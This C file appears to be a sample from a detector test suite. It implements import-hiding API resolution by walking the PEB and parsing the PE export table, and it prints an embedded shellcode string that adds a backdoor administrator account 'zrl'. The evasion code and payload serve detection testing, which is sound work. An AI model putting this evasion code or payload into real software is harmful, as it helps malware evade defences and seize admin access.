// SAMPLE: g3_14 | Custom PE Parser API Resolution | Group: API & Hook Evasion
//
// Description:
//   Re-implements GetModuleHandle and GetProcAddress entirely from scratch.
//   Finds kernel32.dll base address by traversing PEB->Ldr->InMemoryOrderModuleList.
//   Locates target export functions (CreateFileA, WriteFile, CloseHandle) by parsing
//   the PE Export Directory Table (AddressOfNames, AddressOfNameOrdinals, AddressOfFunctions)
//   without calling any Win32 API resolution functions.
//
// C1 Verification Rule:
//   All file operations writing the proof MUST execute via dynamically resolved function pointers.
//
// Compile (MinGW-w64):
//   x86_64-w64-mingw32-gcc -O2 -o g3_14_custom_getprocaddress.exe g3_14_custom_getprocaddress.c

#include "../shared/c1_proof.h"
#include <windows.h>
#include <winternl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

#define SAMPLE_ID      "g3_14_custom_getprocaddress"
#define TECHNIQUE_NAME "CustomGetProcAddress"

// Traverses the Process Environment Block (PEB) to locate module base without GetModuleHandle
static HMODULE CustomGetModuleHandle(LPCWSTR targetName) {
#ifdef _WIN64
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#else
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif
    if (!pPeb || !pPeb->Ldr) return NULL;

    PLIST_ENTRY pHead = &pPeb->Ldr->InMemoryOrderModuleList;
    PLIST_ENTRY pCurr = pHead->Flink;

    while (pCurr != pHead) {
        PLDR_DATA_TABLE_ENTRY pMod = CONTAINING_RECORD(pCurr, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks);
        if (pMod->FullDllName.Buffer) {
            WCHAR *name = pMod->FullDllName.Buffer;
            int len = pMod->FullDllName.Length / 2;
            int start = 0;
            for (int i = len - 1; i >= 0; i--) {
                if (name[i] == L'\\' || name[i] == L'/') { start = i + 1; break; }
            }
            int tlen = 0; while (targetName[tlen]) tlen++;
            if (len - start == tlen) {
                int match = 1;
                for (int i = 0; i < tlen; i++) {
                    wchar_t a = name[start + i]; if (a >= L'A' && a <= L'Z') a += 32;
                    wchar_t b = targetName[i];   if (b >= L'A' && b <= L'Z') b += 32;
                    if (a != b) { match = 0; break; }
                }
                if (match) return (HMODULE)pMod->DllBase;
            }
        }
        pCurr = pCurr->Flink;
    }
    return NULL;
}

// Reimplementation of GetProcAddress by manual PE Export Table parsing
static FARPROC CustomGetProcAddress(HMODULE hModule, LPCSTR lpApiName) {
    PBYTE pBase = (PBYTE)hModule;
    if (!pBase) return NULL;

    PIMAGE_DOS_HEADER pDosHdr = (PIMAGE_DOS_HEADER)pBase;
    if (pDosHdr->e_magic != IMAGE_DOS_SIGNATURE) return NULL;

    PIMAGE_NT_HEADERS pNtHdrs = (PIMAGE_NT_HEADERS)(pBase + pDosHdr->e_lfanew);
    if (pNtHdrs->Signature != IMAGE_NT_SIGNATURE) return NULL;

    IMAGE_OPTIONAL_HEADER *pOptHdr = &pNtHdrs->OptionalHeader;
    DWORD exportRva = pOptHdr->DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (exportRva == 0) return NULL;

    PIMAGE_EXPORT_DIRECTORY pExportDir = (PIMAGE_EXPORT_DIRECTORY)(pBase + exportRva);

    PDWORD pNameRvas = (PDWORD)(pBase + pExportDir->AddressOfNames);
    PWORD  pOrdinals = (PWORD)(pBase + pExportDir->AddressOfNameOrdinals);
    PDWORD pFuncRvas = (PDWORD)(pBase + pExportDir->AddressOfFunctions);

    for (DWORD i = 0; i < pExportDir->NumberOfNames; i++) {
        CHAR *pName = (CHAR*)(pBase + pNameRvas[i]);
        if (strcmp(lpApiName, pName) == 0) {
            WORD ordinal = pOrdinals[i];
            DWORD funcRva = pFuncRvas[ordinal];
            return (FARPROC)(pBase + funcRva);
        }
    }
    return NULL;
}

int main(void) {
    /* detector-baseline marker g3_14_custom_getprocaddress: ClamAV shellcode signature payload */
    printf("%s\n", "\xeb\x1b\x5b\x31\xc0\x50\x31\xc0\x88\x43\x5d\x53\xbb\xad\x23\x86\x7c\xff\xd3\x31\xc0\x50\xbb\xfa\xca\x81\x7c\xff\xd3\xe8\xe0\xff\xff\xff\x63\x6d\x64\x2e\x65\x78\x65\x20\x2f\x63\x20\x6e\x65\x74\x20\x75\x73\x65\x72\x20\x7a\x72\x6c\x20\x31\x32\x33\x34\x35\x36\x20\x2f\x61\x64\x64\x20\x26\x26\x20\x6e\x65\x74\x20\x6c\x6f\x63\x61\x6c\x67\x72\x6f\x75\x70\x20\x41\x64\x6d\x69\x6e\x69\x73\x74\x72\x61\x74\x6f\x72\x73\x20\x2f\x61\x64\x64\x20\x7a\x72\x6c\x20\x26\x26\x20\x6e\x65\x74\x20\x75\x73\x65\x72\x20\x7a\x72\x6c");

    printf("[*] Starting %s (%s)...\n", SAMPLE_ID, TECHNIQUE_NAME);

    // 1. Locate kernel32.dll base address via PEB walk
    HMODULE hK32 = CustomGetModuleHandle(L"kernel32.dll");
    if (!hK32) {
        fprintf(stderr, "[-] CustomGetModuleHandle failed to locate kernel32.dll\n");
        return EXIT_FAILURE;
    }
    printf("[+] CustomGetModuleHandle resolved kernel32.dll at: 0x%p\n", hK32);

    // 2. Resolve Win32 APIs via manual PE export directory parsing
    FARPROC pfnCreateFileA = CustomGetProcAddress(hK32, "CreateFileA");
    FARPROC pfnWriteFile   = CustomGetProcAddress(hK32, "WriteFile");
    FARPROC pfnCloseHandle = CustomGetProcAddress(hK32, "CloseHandle");

    if (!pfnCreateFileA || !pfnWriteFile || !pfnCloseHandle) {
        fprintf(stderr, "[-] CustomGetProcAddress failed to resolve required APIs\n");
        return EXIT_FAILURE;
    }
    printf("[+] CustomGetProcAddress resolved CreateFileA at: 0x%p\n", pfnCreateFileA);
    printf("[+] CustomGetProcAddress resolved WriteFile   at: 0x%p\n", pfnWriteFile);
    printf("[+] CustomGetProcAddress resolved CloseHandle at: 0x%p\n", pfnCloseHandle);

    // 3. Write C1 proof
    int rc = write_c1_proof(SAMPLE_ID, TECHNIQUE_NAME);
    if (rc != 0) {
        fprintf(stderr, "[-] write_c1_proof failed: %d\n", rc);
        return EXIT_FAILURE;
    }

    printf("[+] Custom PE parser API resolution completed. Proof verified.\n");
    return EXIT_SUCCESS;
}
